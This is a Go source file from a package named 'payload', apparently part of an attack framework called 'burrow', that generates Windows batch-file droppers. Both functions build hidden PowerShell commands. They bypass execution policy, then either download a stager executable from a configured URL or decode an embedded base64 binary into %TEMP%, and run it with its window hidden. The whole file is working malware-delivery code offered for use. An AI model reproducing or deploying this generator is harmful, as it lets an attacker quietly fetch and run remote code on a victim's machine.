package payload

import (
	"fmt"
	"strings"
)

func generateBAT(cfg Config) ([]byte, error) {
	if cfg.Embed != "" {
		return generateBATEmbedded(cfg)
	}
	args := buildAgentArgs(cfg)
	dl := downloadURL(cfg)
	template := `@echo off
powershell -ExecutionPolicy Bypass -NoProfile -NonInteractive -WindowStyle Hidden -Command "[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;(New-Object Net.WebClient).DownloadFile('%s','%%TEMP%%\burrow_stager.exe');Start-Process '%%TEMP%%\burrow_stager.exe' -ArgumentList '-c','%s' -WindowStyle Hidden"
`
	return []byte(fmt.Sprintf(template, dl, args)), nil
}

func generateBATEmbedded(cfg Config) ([]byte, error) {
	b64, err := loadEmbeddedBinary(cfg.Embed)
	if err != nil {
		return nil, err
	}
	args := buildAgentArgs(cfg)
	template := `@echo off
powershell -ExecutionPolicy Bypass -NoProfile -NonInteractive -WindowStyle Hidden -Command "$b='B64_PLACEHOLDER';$bytes=[Convert]::FromBase64String($b);[IO.File]::WriteAllBytes($env:TEMP+'\burrow_stager.exe',$bytes);Start-Process $env:TEMP'\burrow_stager.exe' -ArgumentList '-c','AGENT_ARGS_EMBED' -WindowStyle Hidden"
`
	out := strings.ReplaceAll(template, "B64_PLACEHOLDER", b64)
	out = strings.ReplaceAll(out, "AGENT_ARGS_EMBED", args)
	return []byte(out), nil
}